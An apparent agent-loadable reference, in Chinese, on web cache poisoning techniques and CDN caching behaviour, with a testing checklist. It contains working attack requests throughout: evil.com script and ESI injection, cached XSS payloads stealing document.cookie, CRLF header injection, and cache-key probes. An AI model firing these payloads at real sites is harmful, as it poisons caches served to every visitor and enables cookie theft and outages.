# Web 缓存投毒技术 — 进阶参考

> **加载判据**：当你需要清晰区分缓存投毒与缓存欺骗、无键请求头/参数投毒技术、Fat GET 缓存投毒、参数隐遁（parameter cloaking）、特定 CDN 的行为，或 Vary 头攻击时，加载本文。
## 1. WEB 缓存投毒 vs WEB 缓存欺骗

这是**两类不同的攻击** — 不要混淆。

| 维度 | 缓存投毒 | 缓存欺骗 |
|---|---|---|
| **目标** | 向所有用户投递**恶意内容** | 窃取**受害者的已认证数据** |
| **谁触发** | 攻击者发送投毒请求 | 受害者访问构造好的 URL |
| **被缓存的内容** | 攻击者控制的响应（XSS、重定向） | 受害者的已认证响应 |
| **谁受害** | 所有命中该缓存的用户 | 数据被缓存的那个特定受害者 |
| **攻击者的角色** | 主动（发送带无键投毒的请求） | 被动（等待受害者，然后读取缓存） |
| **关键技术** | 操纵无键输入 | 路径混淆 / 追加扩展名 |
| **检测信号** | 响应中出现意料之外的注入内容 | 无需认证即可访问已认证内容 |

### 攻击流程对比

```
CACHE POISONING:
  Attacker → 发送带 X-Forwarded-Host: evil.com 的请求
  → 缓存存储了含 evil.com 引用的响应
  → 普通用户拿到被投毒的响应

CACHE DECEPTION:
  Attacker → 诱骗受害者访问 /profile/x.css
  → 服务器返回受害者的 profile 数据（忽略 x.css）
  → 缓存存储该响应（以为它是静态 CSS）
  → 攻击者请求 /profile/x.css → 读到受害者的数据
```## 2. 无键请求头投毒

### 2.1 缓存键基础

**缓存键**（cache key）是缓存用来判断某个已存响应是否匹配某个请求的依据。通常包括：
- HTTP 方法
- Host 请求头
- URL 路径
- 查询字符串（有时）

**通常不包含**（= 无键）：
- 大多数请求头
- Cookie（有时）
- 请求体（对 GET 而言）

如果某个无键输入被**反射**到响应中，就可能被投毒。

### 2.2 X-Forwarded-Host 投毒

最常见的缓存投毒载体。

```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

HTTP/1.1 200 OK
...
<script src="https://evil.com/static/app.js"></script>
```

如果 `X-Forwarded-Host` 不在缓存键中，却被反射到响应里 → 投毒会让所有请求 `/` 的用户加载 `evil.com` 的 JavaScript。

**常见反射点**：
- `<script src="...">` 与 `<link href="...">`
- Open Graph meta 标签：`<meta property="og:url" content="...">`
- Canonical 链接：`<link rel="canonical" href="...">`
- 资源预取：`<link rel="dns-prefetch" href="...">`
- 动态 import maps

### 2.3 X-Forwarded-Scheme / X-Forwarded-Proto

在缓存响应中强制 HTTPS → HTTP 降级：

```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Scheme: http

HTTP/1.1 301 Moved
Location: http://target.com/    ← 现在是 HTTP，而非 HTTPS
```

缓存存储了指向 HTTP 的重定向 → 对所有命中缓存的用户构成 MITM 机会。

### 2.4 X-Original-URL / X-Rewrite-URL

某些框架（IIS/ASP.NET、Symfony）用这些请求头覆盖请求路径：

```http
GET / HTTP/1.1
Host: target.com
X-Original-URL: /admin/delete-user?id=1

Cache key = GET /
但服务器处理的是 /admin/delete-user?id=1
响应被缓存在 /
```

### 2.5 多个 Host 请求头

```http
GET / HTTP/1.1
Host: target.com
Host: evil.com

# 有些缓存以第一个 Host 为键，有些应用用最后一个 Host
# 若缓存以 target.com 为键，而应用反射 evil.com → 被投毒
```

### 2.6 X-Forwarded-Port

```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Port: 1337

# 若端口被反射进绝对 URL：
# <a href="https://target.com:1337/path">
# 可能导致资源加载失败 → 通过缓存投毒实现 DoS
```

### 2.7 发现方法

```bash
# 第 1 步：识别缓存（检查响应头）
curl -v https://target.com/ 2>&1 | grep -i "x-cache\|age\|via\|cf-cache"

# 第 2 步：寻找被反射的无键请求头
# 用唯一的请求头值发送请求：
curl -H "X-Forwarded-Host: canary123.com" https://target.com/ | grep "canary123"
curl -H "X-Forwarded-Scheme: canary" https://target.com/ | grep "canary"
curl -H "X-Original-URL: /canary" https://target.com/ | grep "canary"

# 第 3 步：验证它是无键的
# 发送正常请求 → 检查 canary 值是否出现在缓存响应中：
curl https://target.com/ | grep "canary123"
# 若找到 → 投毒成功

# 工具：Param Miner（Burp 扩展）可自动化发现无键请求头
```## 3. 无键参数投毒

### 3.1 概念

有些查询参数被排除在缓存键之外（用于跟踪、分析等），但会被反射到响应中。

### 3.2 常见无键参数

```
utm_content      utm_source       utm_medium       utm_campaign
utm_term         fbclid           gclid            _ga
dclid            msclkid          mc_eid           ref
callback         jsonp            _                cb
```

### 3.3 攻击示例

```http
GET /page?utm_content="><script>alert(1)</script> HTTP/1.1
Host: target.com

HTTP/1.1 200 OK
...
<a href="/page?utm_content="><script>alert(1)</script>">Share</a>
```

缓存键：`GET /page`（utm_content 被排除）
响应：含 XSS 载荷
结果：所有访问 `/page` 的用户都会中招 XSS。

### 3.4 参数发现

```bash
# Burp Param Miner："Guess query parameters" 扫描

# 手工方法：追加唯一参数，看缓存键是否变化
curl "https://target.com/page?cachebuster=abc123" -v
# → X-Cache: MISS（新的缓存条目？还是与 /page 相同？）

curl "https://target.com/page" -v
# → X-Cache: HIT 且响应与之前相同？那么 /page 就是键（查询串被排除）
# → X-Cache: MISS？那么查询串在键里
```

### 3.5 JavaScript 中的被反射参数

```http
GET /page?callback=alert HTTP/1.1

HTTP/1.1 200 OK
<script>
var config = {
  callback: "alert",  // 从查询参数反射而来
  ...
};
</script>
```

如果 `callback` 被排除在缓存键之外，却被反射进 JavaScript：

```http
GET /page?callback=alert(document.cookie)// HTTP/1.1
```

结果会被缓存，作用于所有请求 `/page` 的用户。
## 4. FAT GET 缓存投毒

### 4.1 概念

有些源站会接受并处理 GET 请求的**请求体**（尽管 RFC 不推荐）。如果缓存忽略请求体（不在缓存键中），而源站反射请求体内容，响应就可能被投毒。

### 4.2 示例

```http
GET /api/config HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

callback=alert(1)

HTTP/1.1 200 OK
Content-Type: application/javascript
Cache-Control: public, max-age=3600

alert(1)({"theme":"default","lang":"en"})
```

缓存键：`GET /api/config`（请求体未包含）
响应：含攻击者的 callback 值
结果：所有用户在加载 `/api/config` 时都会执行 `alert(1)`。

### 4.3 检测

```bash
# 第 1 步：检查源站是否处理 GET 请求体
curl -X GET https://target.com/api/endpoint \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "param=canary_value"
# 检查 canary_value 是否出现在响应中

# 第 2 步：检查响应是否被缓存
curl https://target.com/api/endpoint
# 检查 X-Cache 头以及 canary_value 是否残留

# 若 canary 出现在缓存响应中 → 确认存在 Fat GET 投毒
```

### 4.4 会处理 GET 请求体的框架

| 框架 | GET 请求体处理 |
|---|---|
| Ruby on Rails | 是（默认解析） |
| Express.js | 取决于中间件（body-parser） |
| Django | 是（带 body 的 GET 会填充 request.POST） |
| Flask | 是（request.form 可用） |
| ASP.NET | 取决于 model binding 配置 |
| Spring | 取决于 `@RequestBody` 注解 |
## 5. 参数隐遁

### 5.1 分号作为参数分隔符

有些平台把 `;` 当作参数分隔符，有些则不然：

```http
GET /page?legit=value;poison=xss HTTP/1.1

# Ruby on Rails：解析为两个参数：legit=value、poison=xss
# PHP：解析为一个参数：legit=value;poison=xss
# 缓存（Varnish）：可能把 "legit=value;poison=xss" 当作不透明字符串作键
```

**利用**：如果缓存以完整查询串为键，而后端把 `;` 解析为分隔符：

```http
GET /page?legit=value;callback=alert(1) HTTP/1.1

# 缓存键：/page?legit=value;callback=alert(1)
# 源站解析为：legit=value 和 callback=alert(1)
# 响应反射：callback 中的 alert(1)
# 下一次请求 /page?legit=value;callback=alert(1) 会拿到被投毒的响应
```

### 5.2 不同的分隔符解析

| 平台 | `;` 的行为 | `&` 的行为 |
|---|---|---|
| PHP | 字面量（属于值的一部分） | 参数分隔符 |
| Ruby on Rails | 参数分隔符 | 参数分隔符 |
| Java (Servlet) | 参数分隔符（路径中的 `;` = 路径参数） | 参数分隔符 |
| ASP.NET | 取决于配置 | 参数分隔符 |
| Node.js (querystring) | 字面量 | 参数分隔符 |
| Python (urllib) | 可配置为分隔符 | 参数分隔符 |

### 5.3 重复参数

```http
GET /page?param=safe&param=<script>alert(1)</script> HTTP/1.1

# 缓存可能以第一次出现为键：param=safe
# 源站可能用最后一次出现：param=<script>alert(1)</script>
```

| 平台 | 重复参数的行为 |
|---|---|
| PHP | 最后一个值生效 |
| ASP.NET | 逗号拼接（两个值都保留） |
| Ruby on Rails | 最后一个值生效 |
| Python Flask | 第一个值生效 |
| Java Servlet | 第一个值生效（`getParameter`），全部值（`getParameterValues`） |
| Node.js Express | 所有值组成数组 |

### 5.4 URL 路径参数隐遁

```http
# URL 路径中的分号（Java servlet 路径参数）：
GET /page;jsessionid=abc;param=value HTTP/1.1

# Tomcat/Jetty：从路径中剥离 ;param=value
# 缓存：可能把完整路径放进键，或按不同方式剥离
```## 6. 特定 CDN 的行为

### 6.1 Cloudflare

```
# 缓存状态头：cf-cache-status
# 取值：HIT, MISS, EXPIRED, DYNAMIC, BYPASS

# 默认缓存：按文件扩展名（.js、.css、.png 等）
# 查询字符串：默认包含在缓存键中
# 键中的请求头：仅 Host

# Page Rules：可强制缓存 HTML / API 响应
# 是否遵循 Cache-Control：是

# 绕过方法：
# - 在源站设置 Cache-Control: no-cache
# - 使用 __cf_chl_jschl_tk__（Cloudflare 挑战 token）— 不在键中

# 值得注意的行为：
# - Cloudflare Workers 可以修改缓存键
# - 会添加 cf-connecting-ip 头（无键，可能被反射）
# - True-Client-IP 头（在部分套餐中无键）
```

### 6.2 AWS CloudFront

```
# 缓存状态头：x-cache（Hit from cloudfront / Miss from cloudfront）
# 还有：x-amz-cf-id、x-amz-cf-pop

# 默认缓存键：Host + URI 路径 + 查询字符串
# 查询字符串：可配置（全部、无、白名单）
# 键中的请求头：可通过 Cache Policy 配置（Host、Accept 等）
# 键中的 Cookie：可配置（全部、无、白名单）

# 坑点：
# - 默认：查询字符串不在缓存键中（必须配置）
# - 默认：Cookie 不在缓存键中
# - 可以把特定请求头/Cookie 加入键的白名单

# 投毒机会：
# 若查询字符串被排除 → 追加被反射的参数 → 投毒
# 若 X-Forwarded-Host 不在键中却被反射 → 经典投毒
```

### 6.3 Akamai

```
# 缓存状态头：X-Cache（TCP_HIT、TCP_MISS）
# 还有：X-Akamai-Request-ID

# 缓存键（默认）：Host + 路径 + 查询（可配置）
# "Cache ID Modification" 特性：自定义键的组成
# "Remove Vary Header" 特性：剥离 Vary

# 值得注意的行为：
# - Pragma: akamai-x-cache-on（开启缓存调试）
# - Pragma: akamai-x-get-cache-key（暴露缓存键）
# - Akamai-Transform 头（可影响响应）
# - True-Client-IP（无键，可能被反射）

# 暴露缓存键（若调试已开启）：
curl -H "Pragma: akamai-x-get-cache-key" https://target.com/ -v
```

### 6.4 Varnish

```
# 缓存状态头：X-Varnish（两个 ID = HIT，一个 ID = MISS）
# 还有：Age、Via (varnish)

# 默认缓存键：req.url（路径 + 查询）
# VCL 定制：vcl_hash 中的 hash_data()
# 默认：不缓存带 Cookie 头的请求

# 值得注意的行为：
# - obj.hits 表示缓存命中次数
# - X-Varnish-Cache 头（自定义）
# - 内建行为：在缓存命中时剥离 If-Modified-Since

# VCL 键检查：
# 若能访问 VCL 配置，查看 vcl_hash 中的键组成
# sub vcl_hash {
#   hash_data(req.url);
#   hash_data(req.http.host);
# }
```

### 6.5 Fastly

```
# 缓存状态头：X-Cache（HIT、MISS）
# 还有：X-Served-By、X-Cache-Hits、X-Timer

# Fastly 底层使用 Varnish
# 基于 VCL 的配置
# 默认缓存键：URL + Host
# Surrogate-Control 头：为 CDN 覆盖 Cache-Control
# Fastly-Debug: 1（若已开启 → 暴露缓存细节）

# 值得注意的行为：
# - Surrogate-Key 头用于定点清除
# - 支持 stale-while-revalidate
# - 支持 ESI（Edge Side Includes）— 可作为攻击载体
```

### 6.6 CDN 缓存键对比

| CDN | 默认缓存键组成 | 查询字符串默认 | Cookie 默认 |
|---|---|---|---|
| Cloudflare | Host + 路径 + 查询 | 包含 | 排除 |
| CloudFront | Host + 路径（查询可配置） | 默认排除 | 排除 |
| Akamai | Host + 路径 + 查询 | 包含 | 排除 |
| Varnish | URL（路径 + 查询） | 包含 | 排除（带 Cookie 即不缓存） |
| Fastly | Host + URL | 包含 | 排除 |
| Nginx (proxy_cache) | `$scheme$proxy_host$request_uri` | 包含 | 排除 |
## 7. VARY 头操纵

### 7.1 Vary 的工作方式

`Vary` 头告诉缓存哪些请求头会影响响应。缓存必须为被 Vary 的请求头的不同取值分别存储条目。

```http
HTTP/1.1 200 OK
Vary: Accept-Encoding, Accept-Language
```

这意味着：缓存必须以 `Accept-Encoding` 和 `Accept-Language` 的取值作键。

### 7.2 缓存分区攻击

如果 `Vary` 未包含应用用来生成不同内容的某个请求头：

```http
# 应用根据 User-Agent 返回不同内容：
GET / HTTP/1.1
User-Agent: Mozilla/5.0 (mobile)
→ 返回移动版

GET / HTTP/1.1  
User-Agent: Mozilla/5.0 (desktop)
→ 返回桌面版

# 若 Vary 不包含 User-Agent：
# 缓存会为所有 User-Agent 值只存一份响应
# 攻击者可以用桌面版内容投毒移动端用户（反之亦然）
```

### 7.3 Vary 头注入

如果攻击者能影响 Vary 头的取值：

```http
# 应用根据请求设置 Vary：
Vary: Accept-Encoding, X-Custom-Header

# 若攻击者添加 X-Custom-Header：
GET / HTTP/1.1
X-Custom-Header: unique-value

# 缓存为该唯一值创建新分区
# 攻击者只投毒这个分区
# 然后把受害者链接到带相同 X-Custom-Header 值的 URL
```

### 7.4 Vary: *（通配符）

```http
Vary: *
```

告诉缓存永不返回缓存版本。有些缓存遵循，有些不理。

| CDN | Vary: * 的行为 |
|---|---|
| Cloudflare | 不缓存 |
| CloudFront | 不缓存 |
| Varnish | 取决于 VCL 配置 |
| Nginx | 不缓存（默认） |

### 7.5 缺失 Vary 作为一种漏洞

```
# 应用返回个性化内容：
GET /dashboard HTTP/1.1
Cookie: session=USER_A_TOKEN
→ 返回用户 A 的 dashboard

# 若响应缺少 Vary: Cookie 且缓存存储了它：
# → 用户 B 请求 /dashboard → 拿到用户 A 被缓存的 dashboard
# 这就是缓存欺骗（且无需受害者访问构造好的 URL）
```## 8. 进阶技术

### 8.1 通过错误页面投毒

```http
# 触发一个带注入内容的 404：
GET /nonexistent%0D%0AX-Injected:%20yes HTTP/1.1
Host: target.com

# 若 404 页面反射请求路径且被缓存：
# 所有请求该路径的用户都会拿到被注入的错误页
```

### 8.2 Edge Side Includes (ESI) 注入

```http
# 若 CDN 支持 ESI 且反射无键输入：
GET / HTTP/1.1
X-Forwarded-Host: evil.com

Response:
<esi:include src="http://evil.com/xss.html"/>

# ESI 由缓存/CDN 处理 → 抓取并包含 evil 内容
```

### 8.3 通过响应头注入投毒

```http
# 若无键请求头被反射进响应头：
GET / HTTP/1.1
X-Custom: value\r\nSet-Cookie: admin=true

# 响应：
X-Custom: value
Set-Cookie: admin=true

# 被缓存 → 所有用户都拿到被注入的 Set-Cookie
```

### 8.4 Web 缓存投毒 DoS

```http
# 投毒响应以返回 403/500/重定向：
GET / HTTP/1.1
X-Forwarded-Host: thisdoesnotexist.com

# 若源站尝试从 thisdoesnotexist.com 加载资源：
# 响应中资源断裂 → 被缓存 → 对所有用户构成 DoS
```

### 8.5 串链：缓存投毒 + XSS

```http
# 第 1 步：找到被反射进 HTML 的无键请求头
GET /page HTTP/1.1
X-Forwarded-Host: "><script>alert(document.cookie)</script>.com

# 第 2 步：响应（若未净化地反射）：
<link rel="canonical" href="https://"><script>alert(document.cookie)</script>.com/page">

# 第 3 步：缓存存储该响应
# 第 4 步：所有访问 /page 的用户都会执行攻击者的 JavaScript
```## 9. 测试清单

```
□ 识别缓存层与 CDN 产品
  - 检查：X-Cache、cf-cache-status、Age、Via、X-Varnish、X-Served-By
□ 确定缓存键的组成
  - 测试：添加查询参数、请求头、Cookie — 缓存键是否变化？
□ 发现无键输入
  - 请求头：X-Forwarded-Host、X-Forwarded-Scheme、X-Original-URL、True-Client-IP
  - 参数：utm_*、fbclid、gclid、callback、jsonp
  - 请求体：带 body 参数的 GET 请求
□ 检查无键输入是否被反射
  - 在 HTML 正文、JavaScript、响应头、重定向 Location 中
□ 验证被投毒响应确实被缓存
  - 后续干净请求上 X-Cache: HIT
  - 响应仍含投毒内容 → 确认
□ 测试参数隐遁
  - 分号分隔符的差异
  - 重复参数的处理
□ 检查 Vary 头
  - 个性化内容是否缺少 Vary: Cookie？
  - 能否影响 Vary 头的取值？
□ CDN 相关测试
  - 是否支持 ESI？
  - 调试头是否开启？
  - 是否有暴露缓存键的特性？
□ 影响评估
  - 能否通过缓存投毒实现存储型 XSS？
  - 能否通过会话固定实现账户接管？
  - 能否通过资源断裂实现 DoS？
```
